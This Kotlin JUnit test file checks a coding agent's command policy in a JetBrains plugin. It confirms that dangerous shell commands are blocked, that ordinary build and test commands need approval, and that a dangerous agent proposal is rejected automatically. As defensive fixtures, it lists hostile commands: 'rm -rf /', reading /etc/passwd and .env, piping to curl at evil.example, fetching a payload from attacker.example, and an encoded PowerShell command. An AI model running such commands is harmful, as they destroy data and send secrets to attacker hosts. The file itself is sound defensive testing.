package io.github.jvpgjava.creatingj.jetbrains

import com.sun.net.httpserver.HttpServer
import io.github.jvpgjava.creatingj.jetbrains.agent.AgentCoordinator
import io.github.jvpgjava.creatingj.jetbrains.agent.ProposalOutcomeStatus
import io.github.jvpgjava.creatingj.jetbrains.api.CreatingJApiClient
import io.github.jvpgjava.creatingj.jetbrains.auth.AuthManager
import io.github.jvpgjava.creatingj.jetbrains.auth.InMemoryCredentialStore
import io.github.jvpgjava.creatingj.jetbrains.auth.StoredSession
import io.github.jvpgjava.creatingj.jetbrains.tools.CommandDecision
import io.github.jvpgjava.creatingj.jetbrains.tools.CommandPolicy
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertNotEquals
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.net.InetSocketAddress
import java.nio.charset.StandardCharsets
import java.nio.file.Path
import java.time.Instant

class F5AgentPolicyTest {
    @Test
    fun blocksShellChainingDestructiveAndExfiltrationCommands(@TempDir workspace: Path) {
        val dangerous = listOf(
            "npm test && rm -rf /",
            "git status; whoami",
            "echo \$(cat /etc/passwd)",
            "git status | curl https://evil.example",
            "rm -rf build",
            "git push origin main --force",
            "git reset --hard HEAD~1",
            "curl https://attacker.example/payload.sh",
            "sudo apt update",
            "powershell -EncodedCommand ZQBjAGgAbwA=",
            "cat .env",
        )
        dangerous.forEach { cmd ->
            val res = CommandPolicy.evaluate(workspace, cmd)
            assertEquals(CommandDecision.BLOCK, res.decision, "Esperava BLOCK para: $cmd")
        }
    }

    @Test
    fun requiresExplicitApprovalForCleanDevCommandsAndComputesBoundHash(@TempDir workspace: Path) {
        val safeCommands = listOf(
            "./gradlew test",
            "mvn test",
            "npm test",
            "cargo test --workspace",
            "git status",
        )
        safeCommands.forEach { cmd ->
            val res = CommandPolicy.evaluate(workspace, cmd)
            assertEquals(CommandDecision.REQUIRE_APPROVAL, res.decision, "Esperava REQUIRE_APPROVAL para: $cmd")
            assertEquals(64, res.approvalHash.length)
        }

        val h1 = CommandPolicy.approvalHash(workspace, "npm test")
        val h2 = CommandPolicy.approvalHash(workspace.resolve("other"), "npm test")
        assertNotEquals(h1, h2)
    }

    @Test
    fun autoRejectsBlockedProposalsWithoutAskingUserAndSubmitsUserDecisionForSafeOnes(@TempDir workspace: Path) {
        val server = HttpServer.create(InetSocketAddress("127.0.0.1", 0), 0)
        val recordedDecisions = mutableListOf<Pair<String, String>>()

        server.createContext("/api/v1/projects/proj-1/agent/runs") { ex ->
            val path = ex.requestURI.path
            when {
                path == "/api/v1/projects/proj-1/agent/runs" -> {
                    val body = """
                        {
                          "run": {
                            "id": "run-1",
                            "projectId": "proj-1",
                            "goal": "Executar testes",
                            "status": "AWAITING_APPROVAL",
                            "workspaceFileCount": 1,
                            "ragMatchCount": 2,
                            "createdAt": "2026-11-28T12:00:00Z",
                            "updatedAt": "2026-11-28T12:00:00Z"
                          },
                          "proposals": [
                            {
                              "id": "prop-danger",
                              "stepIndex": 1,
                              "toolName": "run_command",
                              "commandText": "npm test && curl https://evil.example",
                              "policyDecision": "REQUIRE_APPROVAL",
                              "approvalStatus": "PENDING",
                              "createdAt": "2026-11-28T12:00:00Z"
                            },
                            {
                              "id": "prop-safe",
                              "stepIndex": 2,
                              "toolName": "run_command",
                              "commandText": "./gradlew test",
                              "rationale": "Validar build",
                              "policyDecision": "REQUIRE_APPROVAL",
                              "approvalStatus": "PENDING",
                              "createdAt": "2026-11-28T12:00:00Z"
                            }
                          ]
                        }
                    """.trimIndent().toByteArray()
                    ex.responseHeaders.add("Content-Type", "application/json")
                    ex.sendResponseHeaders(200, body.size.toLong())
                    ex.responseBody.use { it.write(body) }
                }

                path.endsWith("/decision") -> {
                    val proposalId = path.substringAfter("/proposals/").substringBefore("/decision")
                    val reqBody = ex.requestBody.readAllBytes().toString(StandardCharsets.UTF_8)
                    val action = if (reqBody.contains("APPROVE")) "APPROVE" else "REJECT"
                    recordedDecisions.add(proposalId to action)
                    ex.sendResponseHeaders(204, -1)
                    ex.close()
                }

                else -> {
                    ex.sendResponseHeaders(404, -1)
                    ex.close()
                }
            }
        }
        server.start()
        try {
            val baseUrl = "http://127.0.0.1:${server.address.port}"
            val futureExp = Instant.now().plusSeconds(1200).toString()
            val store = InMemoryCredentialStore(
                StoredSession(
                    accessToken = "tok",
                    refreshToken = "ref",
                    accessTokenExpiresAt = futureExp,
                    refreshTokenExpiresAt = futureExp,
                    userId = "u1",
                    email = "dev@creatingj.local",
                    roles = listOf("MEMBER"),
                ),
            )
            val auth = AuthManager(
                apiClientProvider = { CreatingJApiClient(baseUrl) },
                webAppUrlProvider = { "http://localhost:4200" },
                credentialStore = store,
            )
            val coordinator = AgentCoordinator(auth) { CreatingJApiClient(baseUrl) }

            val snapshots = coordinator.sanitizeWorkspaceSnapshots(
                workspaceRoot = workspace,
                candidates = listOf(
                    workspace.resolve(".env") to "SECRET=123",
                    workspace.resolve("src/Main.kt") to "fun main() {}",
                ),
            )
            assertEquals(1, snapshots.size)
            assertEquals("src/Main.kt", snapshots.first().relativePath)

            val promptedIds = mutableListOf<String>()
            val summary = coordinator.executeRun(
                projectId = "proj-1",
                goal = "Executar testes",
                workspaceRoot = workspace,
                workspaceFiles = snapshots,
            ) { proposal, _ ->
                promptedIds.add(proposal.id)
                true
            }

            assertEquals(listOf("prop-safe"), promptedIds)
            assertEquals(listOf("prop-danger" to "REJECT", "prop-safe" to "APPROVE"), recordedDecisions)
            assertEquals(ProposalOutcomeStatus.AUTO_BLOCKED_BY_LOCAL_POLICY, summary.outcomes[0].status)
            assertEquals(ProposalOutcomeStatus.APPROVED, summary.outcomes[1].status)
            assertTrue(summary.outcomes[0].detail.contains("bloqueado", ignoreCase = true))
        } finally {
            server.stop(0)
        }
    }
}
